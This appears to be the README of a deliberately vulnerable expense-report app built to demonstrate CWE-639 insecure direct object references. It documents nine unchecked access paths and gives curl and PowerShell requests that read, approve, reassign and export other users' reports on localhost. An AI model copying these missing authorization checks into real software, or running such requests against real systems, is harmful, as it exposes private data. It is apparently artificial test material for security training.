# ExpenseTrack

Internal expense management platform where employees submit expense reports for reimbursement and finance admins review and process reports for their assigned department.

## Technology Stack

- Node.js 18+
- Express 4
- better-sqlite3 (SQLite)
- express-session
- graphql (v16)
- ws (WebSocket)

## Setup

1. Install dependencies:

```bash
cd Examples/CWE-639/JavaScript/ExpenseTrack-App
npm install
```

## Run

```bash
node server.js
```

Application URL:
- http://localhost:3000

## Seeded Accounts

- Employee (Engineering department)
  - username: `alice`
  - password: `alice123`

- Employee (Marketing department)
  - username: `bob`
  - password: `bob123`

- Finance Admin (Engineering department)
  - username: `carol`
  - password: `carol123`

- Finance Admin (Marketing department)
  - username: `dave`
  - password: `dave123`

## Main Routes

- `GET  /` — Login page
- `GET  /register.html` — Registration
- `GET  /dashboard.html` — Employee dashboard (own reports)
- `GET  /report.html?reportId=<id>` — Report detail with chat, receipts, GraphQL tester
- `GET  /admin.html` — Finance admin review queue
- `POST /auth/login` — Login
- `POST /auth/register` — Register
- `GET  /auth/me` — Current session info
- `GET  /api/my/reports` — Session user's own reports
- `GET  /api/reports/:reportId` — Report by ID
- `GET  /api/reports/:reportId/items` — Line items by report ID
- `POST /api/reports/:reportId/submit` — Submit report
- `DELETE /api/reports/:reportId` — Delete report
- `GET  /api/reports/current` — Load report from `selectedReportId` cookie
- `POST /api/reports/:reportId/reassign` — Reassign report owner via `employeeId` body field
- `GET  /api/receipts/:receiptId/download` — Download receipt file
- `GET  /api/reports/:reportId/export` — Export report as CSV
- `PUT  /api/admin/reports/:reportId/status` — Approve or reject (admin)
- `POST /api/admin/reports/:reportId/reimburse` — Trigger reimbursement (admin)
- `GET  /api/admin/reports/:reportId/audit` — Audit trail (admin)
- `GET  /api/reports/search?department=X&employeeId=Y&status=Z` — Search reports with filters
- `GET  /api/comments/:commentId` — Comment detail with parent report context
- `POST /graphql` — GraphQL endpoint
- `WS   ws://localhost:3000` — WebSocket for review room chat

## Endpoint Access Patterns

### 1) HTTP-Based Object Retrieval

`GET /api/reports/:reportId` and `GET /api/reports/:reportId/items` accept the report ID from the URL path. The server fetches and returns the report or its line items for any numeric ID without checking that the report belongs to the requesting user.

### 2) HTTP-Based State-Changing

`POST /api/reports/:reportId/submit` accepts the report ID from the path and changes its status to `submitted`. `PUT /api/admin/reports/:reportId/status` accepts the report ID from the path and sets it to `approved` or `rejected`. Neither endpoint verifies ownership (employee) or department scope (admin).

### 3) Client-Controlled Identifier Persistence

`GET /api/reports/current` reads the `selectedReportId` value from the raw `Cookie` header and returns that report without verifying the requester is authorized to see it. `POST /api/reports/:reportId/reassign` reads `employeeId` from the request body and reassigns the report to that employee without checking the body value against the session user.

### 4) GraphQL Object Access and Mutation

`POST /graphql` exposes a `report(id)` query and `approveReport(reportId)` mutation. The resolvers in `graphql/schema.js` call the database directly using the GraphQL argument, with no ownership or department check.

### 5) Real-Time Channel and Subscription

`ws://localhost:3000` — clients send `{ action: "join", reportId: <id> }` to subscribe to a report's review room. The server joins the client to the room and delivers comment history for any numeric `reportId` without checking that the user is a participant or belongs to the report's department.

### 6) File, Blob, and Export Reference

`GET /api/receipts/:receiptId/download` serves the receipt file for any `receiptId` in the path. `GET /api/reports/:reportId/export` generates a CSV of all line items for any `reportId` without checking ownership or department.

### 7) Downstream Service and Indirect Object Access

`POST /api/admin/reports/:reportId/reimburse` forwards the path `reportId` to `reimbursementService.process()`. `GET /api/admin/reports/:reportId/audit` forwards it to `auditService.getHistory()`. Neither checks that `report.department` matches the admin's assigned department before forwarding.

### 8) Search and Listing with User-Controlled Filters

`GET /api/reports/search?department=X&employeeId=Y&status=Z` accepts filter parameters from query string. The server queries the database with the supplied filters and returns all matching reports without checking that the authenticated user is authorized to see each report. An Engineering employee can search `?department=Marketing` to see all Marketing reports, or `?employeeId=2` to list another employee's reports.

### 9) Indirect Relationship Traversal

`GET /api/comments/:commentId` accepts a comment ID from the path, loads the review comment, then loads and includes the full parent expense report in the response. The server does not check whether the authenticated user is authorized to access the report that the comment belongs to. An attacker who cannot access report 102 directly can access comment ID 3 (which belongs to report 102) and learn the report's title, department, status, total amount, and employee ID through the response.

## Verify Sinks

Tests confirm that authenticated users can access and modify resources belonging to other users, and that finance admins from one department can act on reports from another department.
Restart the application to reset data after state-changing tests (`node server.js`).

Seeded data reference:

| Entity | ID | Owner | Department | Notes |
|--------|----|-------|------------|-------|
| Report | 101 | alice (userId 1) | Engineering | status: submitted |
| Report | 102 | bob (userId 2) | Marketing | status: submitted |
| Report | 103 | alice (userId 1) | Engineering | status: draft |
| Receipt | 201 | alice (userId 1) | — | belongs to report 101 |
| Receipt | 202 | bob (userId 2) | — | belongs to report 102 |
| Comment | 1 | carol (userId 3) | — | on report 101 (Engineering) |
| Comment | 2 | alice (userId 1) | — | on report 101 (Engineering) |
| Comment | 3 | dave (userId 4) | — | on report 102 (Marketing) |

### Authenticate

**Linux / macOS:**

```bash
curl -s -c cookies-alice.txt -X POST http://localhost:3000/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' -o /dev/null

curl -s -c cookies-carol.txt -X POST http://localhost:3000/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"carol","password":"carol123"}' -o /dev/null
```

**Windows (PowerShell):**

```powershell
$alice = New-Object Microsoft.PowerShell.Commands.WebRequestSession
Invoke-WebRequest -Uri "http://localhost:3000/auth/login" -Method POST `
  -ContentType "application/json" -Body '{"username":"alice","password":"alice123"}' `
  -WebSession $alice -UseBasicParsing | Out-Null

$carol = New-Object Microsoft.PowerShell.Commands.WebRequestSession
Invoke-WebRequest -Uri "http://localhost:3000/auth/login" -Method POST `
  -ContentType "application/json" -Body '{"username":"carol","password":"carol123"}' `
  -WebSession $carol -UseBasicParsing | Out-Null
```

### 1) HTTP-Based Object Retrieval

Alice reads Bob's report 102 (Marketing) and its line items using her own session.

**Linux / macOS:**

```bash
curl -s -b cookies-alice.txt http://localhost:3000/api/reports/102
curl -s -b cookies-alice.txt http://localhost:3000/api/reports/102/items
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/reports/102" -WebSession $alice -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/reports/102/items" -WebSession $alice -UseBasicParsing
```

**Expected:** HTTP 200 with Bob's report title, amount, department, and line items.

### 2) HTTP-Based State-Changing

Alice submits Bob's report 102. Carol (Engineering admin) approves Bob's Marketing report 102.

**Linux / macOS:**

```bash
curl -s -b cookies-alice.txt -X POST http://localhost:3000/api/reports/102/submit -o /dev/null && echo "submitted"
curl -s -b cookies-carol.txt -X PUT http://localhost:3000/api/admin/reports/102/status \
  -H "Content-Type: application/json" -d '{"status":"approved"}'
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/reports/102/submit" -Method POST -WebSession $alice -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/admin/reports/102/status" -Method PUT `
  -ContentType "application/json" -Body '{"status":"approved"}' -WebSession $carol -UseBasicParsing
```

**Expected:** HTTP 200 `{"ok":true}` for both. Carol, an Engineering admin, successfully approved a Marketing department report.

### 3) Client-Controlled Identifier Persistence

Alice sets a cookie pointing to Bob's report 102, then calls the cookie-load endpoint.

**Linux / macOS:**

```bash
curl -s -b cookies-alice.txt -b "selectedReportId=102" http://localhost:3000/api/reports/current
```

**Windows (PowerShell):**

```powershell
$alice.Cookies.Add((New-Object System.Net.Cookie("selectedReportId","102","/","localhost")))
Invoke-WebRequest -Uri "http://localhost:3000/api/reports/current" -WebSession $alice -UseBasicParsing
```

**Expected:** HTTP 200 with Bob's report data loaded from the cookie value.

Alice reassigns report 101 to employee ID 2 (Bob) by supplying a different `employeeId` in the body.

**Linux / macOS:**

```bash
curl -s -b cookies-alice.txt -X POST http://localhost:3000/api/reports/101/reassign \
  -H "Content-Type: application/json" -d '{"employeeId":2}'
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/reports/101/reassign" -Method POST `
  -ContentType "application/json" -Body '{"employeeId":2}' -WebSession $alice -UseBasicParsing
```

**Expected:** HTTP 200 `{"ok":true}`. Report 101 is now owned by Bob.

### 4) GraphQL Object Access and Mutation

Alice queries Bob's report 102 via GraphQL. Carol approves Bob's Marketing report 102 via GraphQL mutation.

**Linux / macOS:**

```bash
curl -s -b cookies-alice.txt -X POST http://localhost:3000/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ report(id: 102) { id title status totalAmount department } }"}'

curl -s -b cookies-carol.txt -X POST http://localhost:3000/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"mutation { approveReport(reportId: 102) { id title status } }"}'
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/graphql" -Method POST `
  -ContentType "application/json" `
  -Body '{"query":"{ report(id: 102) { id title status totalAmount department } }"}' `
  -WebSession $alice -UseBasicParsing

Invoke-WebRequest -Uri "http://localhost:3000/graphql" -Method POST `
  -ContentType "application/json" `
  -Body '{"query":"mutation { approveReport(reportId: 102) { id title status } }"}' `
  -WebSession $carol -UseBasicParsing
```

**Expected:** Both return HTTP 200 with data. Carol's mutation sets report 102 to `approved` without any department scope check.

### 5) Real-Time Channel and Subscription

Any authenticated user can join the review room for any reportId via WebSocket, even if they are not authorized to access that report.

To test this through the frontend:

1. Log in as alice in one browser session.
2. Open report.html?reportId=102, which belongs to bob.
3. In a second browser session, log in as bob and also open report.html?reportId=102.
4. Use the chat interface in both sessions and send messages.

**Expected:** alice is able to join and use the review chat for reportId=102, even though that report belongs to bob. Both sessions can exchange messages in the same report room, confirming that the WebSocket flow trusts the user-controlled reportId and does not enforce any ownership or department-based authorization check before allowing access to the report-specific channel.

### 6) File, Blob, and Export Reference

Alice downloads Bob's receipt 202 and exports Bob's report 102 as CSV.

**Linux / macOS:**

```bash
curl -s -b cookies-alice.txt http://localhost:3000/api/receipts/202/download
curl -s -b cookies-alice.txt http://localhost:3000/api/reports/102/export
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/receipts/202/download" -WebSession $alice -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/reports/102/export" -WebSession $alice -UseBasicParsing
```

**Expected:** HTTP 200 with Bob's receipt text and a CSV of Bob's Marketing report line items.

### 7) Downstream Service and Indirect Object Access

Carol (Engineering admin) triggers reimbursement and fetches audit trail for Bob's Marketing report 102.

**Linux / macOS:**

```bash
curl -s -b cookies-carol.txt -X POST http://localhost:3000/api/admin/reports/102/reimburse
curl -s -b cookies-carol.txt http://localhost:3000/api/admin/reports/102/audit
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/admin/reports/102/reimburse" -Method POST -WebSession $carol -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/admin/reports/102/audit" -WebSession $carol -UseBasicParsing
```

**Expected:** HTTP 200 with reimbursement transaction reference and audit history for Bob's report. Carol's department (Engineering) does not match the report's department (Marketing), but the server forwards the request anyway.

### 8) Search and Listing with User-Controlled Filters

Alice searches for Marketing department reports and for Bob's reports by employee ID.

**Linux / macOS:**

```bash
curl -s -b cookies-alice.txt "http://localhost:3000/api/reports/search?department=Marketing"
curl -s -b cookies-alice.txt "http://localhost:3000/api/reports/search?employeeId=2"
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/reports/search?department=Marketing" -WebSession $alice -UseBasicParsing
Invoke-WebRequest -Uri "http://localhost:3000/api/reports/search?employeeId=2" -WebSession $alice -UseBasicParsing
```

**Expected:** HTTP 200 with Bob's Marketing reports. Alice (Engineering employee) can see reports from another department and another user by supplying filter parameters.

### 9) Indirect Relationship Traversal

Alice accesses comment ID 3, which belongs to Bob's report 102 (Marketing). Through the response she learns details about a report she should not have access to.

**Linux / macOS:**

```bash
curl -s -b cookies-alice.txt http://localhost:3000/api/comments/3
```

**Windows (PowerShell):**

```powershell
Invoke-WebRequest -Uri "http://localhost:3000/api/comments/3" -WebSession $alice -UseBasicParsing
```

**Expected:** HTTP 200 with the comment and the parent report context including title, department, status, total amount, and employee ID. Alice cannot directly access report 102 through the scoped `/api/my/reports` endpoint, but she can learn about it through comment ID 3.

## Employee Flows

- Register and log in
- View own expense reports on the dashboard
- Create a report, add line items, upload receipts
- Submit report for review
- Open `report.html?reportId=X` to view detail, export CSV, join review chat
- Use the GraphQL Explorer panel on report.html to query any report by ID

## Finance Admin Flows

- Log in as carol (Engineering) or dave (Marketing)
- View submitted reports from assigned department in the review queue
- Approve, reject, export, reimburse, or view audit trail for any report by ID
- Use the Manual Report Lookup panel to fetch any report by ID
- Use the GraphQL Explorer and Approve via GraphQL panels to query or mutate any report
